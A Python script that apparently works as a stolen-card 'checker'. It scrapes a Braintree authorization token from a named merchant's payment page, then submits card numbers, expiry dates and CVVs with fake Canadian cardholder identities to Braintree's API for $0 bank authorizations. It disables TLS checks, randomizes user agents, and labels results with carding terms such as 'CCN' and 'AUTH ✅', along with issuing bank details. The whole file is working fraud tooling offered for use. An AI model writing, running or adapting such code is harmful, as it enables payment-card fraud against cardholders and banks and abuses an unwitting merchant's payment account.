"""
Direct Braintree Auth Gate  
Uses Bell Alliance with validate=True to perform $0 auth
"""

import requests
import re
import json
import random
import base64
from typing import Tuple, Optional
from faker import Faker
from user_agent import generate_user_agent
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

MERCHANT_URL = "https://bellalliance.ca"


def _generate_session_id() -> str:
    chars = '0123456789abcdef'
    return f"{''.join(random.choice(chars) for _ in range(8))}-{''.join(random.choice(chars) for _ in range(4))}-{''.join(random.choice(chars) for _ in range(4))}-{''.join(random.choice(chars) for _ in range(4))}-{''.join(random.choice(chars) for _ in range(12))}"


def _extract_auth(session: requests.Session, ua: str) -> Optional[str]:
    """Extract Braintree auth from Bell Alliance"""
    url = f"{MERCHANT_URL}/payments/general/"
    
    headers = {
        'User-Agent': ua,
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'Accept-Language': 'en-US,en;q=0.9',
    }
    
    try:
        response = session.get(url, headers=headers, timeout=30, verify=False)
        if response.status_code != 200:
            return None
        
        html = response.text
        
        # Find base64 encoded Braintree token
        token_pattern = r'["=]([A-Za-z0-9+/_=-]{200,})'
        token_matches = re.findall(token_pattern, html)
        
        for token in token_matches:
            try:
                decoded = base64.b64decode(token).decode('utf-8')
                data = json.loads(decoded)
                if 'authorizationFingerprint' in data:
                    return data['authorizationFingerprint']
            except:
                continue
        
        return None
        
    except:
        return None


def _verify_card(session: requests.Session, auth: str, ua: str,
                  card_num: str, card_mon: str, card_yer: str, card_cvc: str,
                  cardholder: str, billing: dict) -> Tuple[str, bool]:
    """
    Verify card via Braintree with validate=True
    This performs a $0 auth that reaches the bank
    """
    url = "https://payments.braintree-api.com/graphql"
    
    full_year = f"20{card_yer}" if len(card_yer) == 2 else card_yer
    session_id = _generate_session_id()
    
    payload = {
        "clientSdkMetadata": {
            "source": "client",
            "integration": "dropin",
            "sessionId": session_id
        },
        "query": """
            mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) {
                tokenizeCreditCard(input: $input) {
                    token
                    creditCard {
                        bin
                        brandCode
                        last4
                        expirationMonth
                        expirationYear
                        binData {
                            prepaid
                            healthcare
                            debit
                            durbinRegulated
                            commercial
                            payroll
                            issuingBank
                            countryOfIssuance
                            productId
                        }
                    }
                }
            }
        """,
        "variables": {
            "input": {
                "creditCard": {
                    "number": card_num,
                    "expirationMonth": card_mon,
                    "expirationYear": full_year,
                    "cvv": card_cvc,
                    "cardholderName": cardholder,
                    "billingAddress": {
                        "streetAddress": billing['address'],
                        "locality": billing['city'],
                        "region": billing['state'],
                        "postalCode": billing['postal'],
                        "countryCodeAlpha2": billing['country']
                    }
                },
                "options": {
                    "validate": True  # This triggers bank verification
                }
            }
        },
        "operationName": "TokenizeCreditCard"
    }
    
    headers = {
        'User-Agent': ua,
        'Content-Type': 'application/json',
        'Accept': '*/*',
        'Authorization': f'Bearer {auth}',
        'Braintree-Version': '2018-05-10',
        'Origin': 'https://assets.braintreegateway.com',
        'Referer': 'https://assets.braintreegateway.com/',
    }
    
    try:
        response = session.post(url, json=payload, headers=headers, timeout=30, verify=False)
        
        if response.status_code == 401:
            return "DECLINED - Auth expired", False
        
        if response.status_code >= 400:
            return f"DECLINED - API error {response.status_code}", False
        
        data = response.json()
        
        if 'errors' in data and data['errors']:
            error_msg = data['errors'][0].get('message', 'Unknown')
            error_lower = error_msg.lower()
            
            if 'cvv' in error_lower or 'cvc' in error_lower or 'security' in error_lower:
                return "CCN", True
            elif 'expired' in error_lower:
                return "DECLINED - Card Expired", True
            elif 'invalid' in error_lower and 'number' in error_lower:
                return "DECLINED - Invalid Number", False
            elif 'do not honor' in error_lower:
                return "DECLINED - Do Not Honor", True
            elif 'insufficient' in error_lower:
                return "DECLINED - Insufficient Funds", True
            elif 'stolen' in error_lower or 'lost' in error_lower:
                return "DECLINED - Lost/Stolen Card", True
            elif 'fraud' in error_lower:
                return "DECLINED - Fraud", True
            elif 'decline' in error_lower:
                return "DECLINED - Bank Declined", True
            
            return f"DECLINED - {error_msg[:40]}", False
        
        token_data = data.get('data', {}).get('tokenizeCreditCard', {})
        token = token_data.get('token')
        card_info = token_data.get('creditCard', {})
        
        if token:
            brand = card_info.get('brandCode', 'Unknown')
            last4 = card_info.get('last4', '****')
            bin_data = card_info.get('binData', {})
            bank = bin_data.get('issuingBank', 'Unknown')
            country = bin_data.get('countryOfIssuance', 'XX')
            
            return f"AUTH ✅ [{brand} ****{last4}] {bank}/{country}", True
        
        return "DECLINED - No token", False
        
    except Exception as e:
        return f"DECLINED - {str(e)[:30]}", False


def check(card_num: str, card_mon: str, card_yer: str, card_cvc: str) -> str:
    """Braintree auth check - $0 verification via validate=True"""
    if len(card_yer) == 4:
        card_yer = card_yer[2:]
    
    session = requests.Session()
    ua = generate_user_agent()
    fake = Faker('en_CA')
    
    cardholder = f"{fake.first_name()} {fake.last_name()}"
    billing = {
        'address': fake.street_address(),
        'city': fake.city(),
        'state': 'ON',
        'postal': fake.postcode(),
        'country': 'CA',
    }
    
    # Get auth token
    auth = _extract_auth(session, ua)
    if not auth:
        return "DECLINED - Could not get auth token"
    
    result, _ = _verify_card(session, auth, ua, 
                              card_num, card_mon, card_yer, card_cvc,
                              cardholder, billing)
    
    return result


if __name__ == "__main__":
    import sys
    if len(sys.argv) >= 5:
        print(check(sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4]))
